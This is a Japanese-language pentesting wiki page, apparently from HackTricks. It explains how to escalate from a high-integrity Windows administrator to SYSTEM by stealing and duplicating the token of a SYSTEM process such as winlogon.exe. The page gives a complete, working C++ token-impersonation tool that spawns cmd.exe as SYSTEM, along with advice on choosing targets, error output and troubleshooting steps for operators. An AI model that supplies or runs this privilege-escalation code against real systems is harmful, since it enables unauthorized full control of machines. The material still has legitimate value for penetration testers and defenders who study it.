# <span class="translation-source-anchor" id="seimpersonate-from-high-to-system"></span>SeImpersonateで高整合性からSYSTEMへ

{{#include ../../banners/hacktricks-training.md}}

このページでは、**手動**で**高整合性の管理者プロセス**から **`NT AUTHORITY\SYSTEM`** へ移行する方法、つまり**保護されていないSYSTEMプロセスを開き、そのトークンを複製して、そのトークンを使って子プロセスを起動する方法**を説明します。

**`SeImpersonatePrivilege`** / **`SeAssignPrimaryTokenPrivilege`** しか持っておらず、**適切なSYSTEMプロセスを開けない**場合は、通常、**Potato / 名前付きパイプ**を使う方法のほうが確実です。

{{#ref}}
named-pipe-client-impersonation.md
{{#endref}}

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

目的が`SYSTEM`になることだけでなく、**可能な限り多くの特権を持つSYSTEMトークン**を得ることであれば、こちらも確認してください。

{{#ref}}
sedebug-+-seimpersonate-copy-token.md
{{#endref}}

## <span class="translation-source-anchor" id="quick-triage"></span>迅速なトリアージ

トークンの窃取を試す前に、まず実行コンテキストを確認してください。

```cmd
whoami /groups | findstr /i "high mandatory"
whoami /priv | findstr /i "SeDebugPrivilege SeImpersonatePrivilege SeAssignPrimaryTokenPrivilege"
```

実践的な注意点：

- **高整合性**の管理者トークンがあれば、通常、**`SeDebugPrivilege`を有効にする**ことで、多くの保護されていないSYSTEMプロセスを開けます。
- 呼び出し元には **`CreateProcessWithTokenW`を使うための`SeImpersonatePrivilege`が必要**です。このAPIが`1314`エラーで失敗した場合は、SYSTEMのプライマリトークンを複製した後で`CreateProcessAsUserW`に切り替えてください。
- 最新のWindowsでは、**`lsass.exe`は適切な対象ではないことがよくあります**。`SeDebugPrivilege`を持つ管理者であっても、**LSA保護 / PPL**によってアクセスがブロックされるためです。代わりに、SYSTEMとして実行されている **`winlogon.exe`**、**`wininit.exe`**、**`services.exe`**、または初期起動時の **`svchost.exe`** を優先してください。
- SYSTEMプロセスのトークンがすべて同じように役立つわけではありません。SYSTEMになれても必要な特権が足りない場合は、この手法が機能しないと決めつけず、別のSYSTEMプロセスを試してください。

## <span class="translation-source-anchor" id="pick-the-pid-carefully"></span>PIDを慎重に選ぶ

これを確実に成功させる最も簡単な方法は、**Administratorsにプロセスの照会とトークンの複製を許可するDACLを持つSYSTEMプロセスを選ぶこと**です。

まずは次の候補を試してください。

- `winlogon.exe`
- `wininit.exe`
- `services.exe`
- SYSTEMとして実行されている初期起動時の`svchost.exe`の一部

通常は次のプロセスを避けてください。

- **RunAsPPL / LSA保護**が有効なホスト上の`lsass.exe`
- `SeDebugPrivilege`を有効にしても`Access denied`を返す、保護対象またはセキュリティ上重要なプロセス

昇格して実行した**Process Explorer**または**Process Hacker**を使って、候補のプロセスやそのトークン／ACLを調べることができます。

### <span class="translation-source-anchor" id="code"></span>コード

以下のコードは[こちらのアクセストークンに関する記事](https://medium.com/@seemant.bisht24/understanding-and-abusing-access-tokens-part-ii-b9069f432962)から引用したものです。このコードは**引数としてプロセスIDを受け取り**、そのプロセスの**ユーザーとして**コマンドシェルを起動します。<sup>[[3]](#references)</sup>\
高整合性プロセスで実行すると、**Systemとして実行されているプロセスのPID**（`winlogon`や`wininit`など）を指定して、SYSTEMとして`cmd.exe`を実行できます。<sup>[[3]](#references)</sup>

```cpp
impersonateuser.exe 1234
```

```cpp:impersonateuser.cpp
// From https://securitytimes.medium.com/understanding-and-abusing-access-tokens-part-ii-b9069f432962

#include <windows.h>
#include <iostream>
#include <Lmcons.h>
BOOL SetPrivilege(
	HANDLE hToken,          // access token handle
	LPCTSTR lpszPrivilege,  // name of privilege to enable/disable
	BOOL bEnablePrivilege   // to enable or disable privilege
)
{
	TOKEN_PRIVILEGES tp;
	LUID luid;
	if (!LookupPrivilegeValue(
		NULL,            // lookup privilege on local system
		lpszPrivilege,   // privilege to lookup
		&luid))        // receives LUID of privilege
	{
		printf("[-] LookupPrivilegeValue error: %u\n", GetLastError());
		return FALSE;
	}
	tp.PrivilegeCount = 1;
	tp.Privileges[0].Luid = luid;
	if (bEnablePrivilege)
		tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
	else
		tp.Privileges[0].Attributes = 0;
	// Enable the privilege or disable all privileges.
	if (!AdjustTokenPrivileges(
		hToken,
		FALSE,
		&tp,
		sizeof(TOKEN_PRIVILEGES),
		(PTOKEN_PRIVILEGES)NULL,
		(PDWORD)NULL))
	{
		printf("[-] AdjustTokenPrivileges error: %u\n", GetLastError());
		return FALSE;
	}
	if (GetLastError() == ERROR_NOT_ALL_ASSIGNED)
	{
		printf("[-] The token does not have the specified privilege. \n");
		return FALSE;
	}
	return TRUE;
}
std::string get_username()
{
	TCHAR username[UNLEN + 1];
	DWORD username_len = UNLEN + 1;
	GetUserName(username, &username_len);
	std::wstring username_w(username);
	std::string username_s(username_w.begin(), username_w.end());
	return username_s;
}
int main(int argc, char** argv) {
	// Print whoami to compare to thread later
	printf("[+] Current user is: %s\n", (get_username()).c_str());
	// Grab PID from command line argument
	char* pid_c = argv[1];
	DWORD PID_TO_IMPERSONATE = atoi(pid_c);
	// Initialize variables and structures
	HANDLE tokenHandle = NULL;
	HANDLE duplicateTokenHandle = NULL;
	STARTUPINFO startupInfo;
	PROCESS_INFORMATION processInformation;
	ZeroMemory(&startupInfo, sizeof(STARTUPINFO));
	ZeroMemory(&processInformation, sizeof(PROCESS_INFORMATION));
	startupInfo.cb = sizeof(STARTUPINFO);
	// Add SE debug privilege
	HANDLE currentTokenHandle = NULL;
	BOOL getCurrentToken = OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES, &currentTokenHandle);
	if (SetPrivilege(currentTokenHandle, L"SeDebugPrivilege", TRUE))
	{
		printf("[+] SeDebugPrivilege enabled!\n");
	}
	// Call OpenProcess(), print return code and error code
	HANDLE processHandle = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, true, PID_TO_IMPERSONATE);
	if (GetLastError() == NULL)
		printf("[+] OpenProcess() success!\n");
	else
	{
		printf("[-] OpenProcess() Return Code: %i\n", processHandle);
		printf("[-] OpenProcess() Error: %i\n", GetLastError());
	}
	// Call OpenProcessToken(), print return code and error code
	BOOL getToken = OpenProcessToken(processHandle, MAXIMUM_ALLOWED, &tokenHandle);
	if (GetLastError() == NULL)
		printf("[+] OpenProcessToken() success!\n");
	else
	{
		printf("[-] OpenProcessToken() Return Code: %i\n", getToken);
		printf("[-] OpenProcessToken() Error: %i\n", GetLastError());
	}
	// Impersonate user in a thread
	BOOL impersonateUser = ImpersonateLoggedOnUser(tokenHandle);
	if (GetLastError() == NULL)
	{
		printf("[+] ImpersonatedLoggedOnUser() success!\n");
		printf("[+] Current user is: %s\n", (get_username()).c_str());
		printf("[+] Reverting thread to original user context\n");
		RevertToSelf();
	}
	else
	{
		printf("[-] ImpersonatedLoggedOnUser() Return Code: %i\n", getToken);
		printf("[-] ImpersonatedLoggedOnUser() Error: %i\n", GetLastError());
	}
	// Call DuplicateTokenEx(), print return code and error code
	BOOL duplicateToken = DuplicateTokenEx(tokenHandle, MAXIMUM_ALLOWED, NULL, SecurityImpersonation, TokenPrimary, &duplicateTokenHandle);
	if (GetLastError() == NULL)
		printf("[+] DuplicateTokenEx() success!\n");
	else
	{
		printf("[-] DuplicateTokenEx() Return Code: %i\n", duplicateToken);
		printf("[-] DupicateTokenEx() Error: %i\n", GetLastError());
	}
	// Call CreateProcessWithTokenW(), print return code and error code
	BOOL createProcess = CreateProcessWithTokenW(duplicateTokenHandle, LOGON_WITH_PROFILE, L"C:\\Windows\\System32\\cmd.exe", NULL, 0, NULL, NULL, &startupInfo, &processInformation);
	if (GetLastError() == NULL)
		printf("[+] Process spawned!\n");
	else
	{
		printf("[-] CreateProcessWithTokenW Return Code: %i\n", createProcess);
		printf("[-] CreateProcessWithTokenW Error: %i\n", GetLastError());
	}
	return 0;
}
```

## <span class="translation-source-anchor" id="useful-api--access-right-notes"></span>便利な API／アクセス権に関する注意点

サンプルでは `MAXIMUM_ALLOWED` を使用していますが、実際の操作では、必要最小限の権限を把握しておくと便利です。

- `OpenProcessToken()` には、**プロセスハンドル**が **`PROCESS_QUERY_LIMITED_INFORMATION`** を指定して開かれていれば十分です。
- `CreateProcessWithTokenW()` を使うには、**プライマリトークンハンドル**に **`TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY`** が必要です。<sup>[[1]](#references)</sup>
- `DuplicateTokenEx()` では、偽装トークンだけでなく、**プライマリトークン**（`TokenPrimary`）を作成する必要があります。
- すでに SYSTEM を偽装しているにもかかわらず、`CreateProcessWithTokenW()` が引き続き `1314` で失敗する場合は、代わりに `CreateProcessAsUserW()` を試してください。

つまり、トークンの照会に必要な権限だけを要求する場合と比べて、**`PROCESS_ALL_ACCESS` を指定して対象プロセスを開く必要は通常なく、要求が過剰になりがちです**。

## <span class="translation-source-anchor" id="error"></span>エラー

SYSTEM の偽装を試しても、うまくいかず、次のような出力が表示される場合があります。

```cpp
[+] OpenProcess() success!
[+] OpenProcessToken() success!
[-] ImpersonatedLoggedOnUser() Return Code: 1
[-] ImpersonatedLoggedOnUser() Error: 5
[-] DuplicateTokenEx() Return Code: 0
[-] DupicateTokenEx() Error: 5
[-] CreateProcessWithTokenW Return Code: 0
[-] CreateProcessWithTokenW Error: 1326
```

これは、高い整合性レベルで実行していても、対象のプロセス／トークンに対する**十分な権限がない**ことを意味します。\
現在の管理者権限で `svchost.exe` プロセスに対して何ができるか、**Process Explorer**（または **Process Hacker**）で確認してみましょう。

1. `svchost.exe` のプロセスを選択します
2. 右クリックして、［プロパティ］を選択します
3. ［Security］タブを開き、右下の［Permissions］ボタンをクリックします
4. ［Advanced］をクリックします
5. ［Administrators］を選択し、［Edit］をクリックします
6. ［Show advanced permissions］をクリックします

![Code - Error: 6. ［Show advanced permissions］をクリックします](<../../images/image (437).png>)

前の画像には、選択したプロセスに対して「Administrators」が持つすべての権限が示されています（`svchost.exe` の場合、「Query」権限しかないことがわかります）。

`winlogon.exe` に対して「Administrators」が持つ権限を確認してください。

![Code - Error: winlogon.exe に対して「Administrators」が持つ権限を確認してください](<../../images/image (1102).png>)

このプロセスに対して「Administrators」は「Read Memory」と「Read Permissions」の権限を持っており、おそらくこれによって、このプロセスが使用するトークンを偽装できます。

### <span class="translation-source-anchor" id="common-failure-causes"></span>よくある失敗の原因

- **`OpenProcess()`／`OpenProcessToken()` → `5 (Access denied)`**：プロセスの DACL によってアクセスが拒否されているか、対象が **保護されたプロセス／PPL** です。別の SYSTEM プロセスを選んでください。
- **`DuplicateTokenEx()` → `5 (Access denied)`**：トークンハンドルを開く際の権限が不足しているか、対象トークンの DACL によって複製が禁止されています。
- **`CreateProcessWithTokenW()` -> `1314`**：呼び出し元では現在、**`SeImpersonatePrivilege`** が有効になっていません。まず有効にするか、複製したプライマリトークンで`CreateProcessAsUserW()`を使用してください。
- **`CreateProcessWithTokenW()` -> `1326`** が前回の失敗に続いて発生した場合：多くの場合、先行するトークンの複製または偽装の処理に失敗したことを意味します。そのため、子プロセスを起動するための使用可能なプライマリトークンがありません。

## <span class="translation-source-anchor" id="operator-notes"></span>実行者向けの注意事項

- すでに**ローカル管理者権限かつ高整合性**で、サービスや名前付きパイプを使った強制処理の連鎖を立ち上げずに、手早く手動でSYSTEM権限を取得したい場合に適した手法です。
- 強化されたWindows 11／Server環境では、**LSA保護がますます一般的になっている**ため、`lsass.exe`は常に読み取り可能だと仮定する手順は脆弱です。**`winlogon.exe`／`wininit.exe`／`services.exe`を最初に試す方が、通常は適しています**。<sup>[[2]](#references)</sup>
- 昇格された管理者デスクトップではなく、**サービスアカウント**のコンテキストに入った場合は、このページの手法よりも**Potato系**の方が通常は適しています。



## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Microsoft：CreateProcessWithTokenW](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw)
- [2] [SensePost：LSASSに触れることなくWindowsのトークンを悪用してActive Directoryを侵害する](https://sensepost.com/blog/2022/abusing-windows-tokens-to-compromise-active-directory-without-touching-lsass/)
- [3] [プロセストークンの理解と悪用 — パートII](https://medium.com/@seemant.bisht24/understanding-and-abusing-access-tokens-part-ii-b9069f432962)

{{#include ../../banners/hacktricks-training.md}}
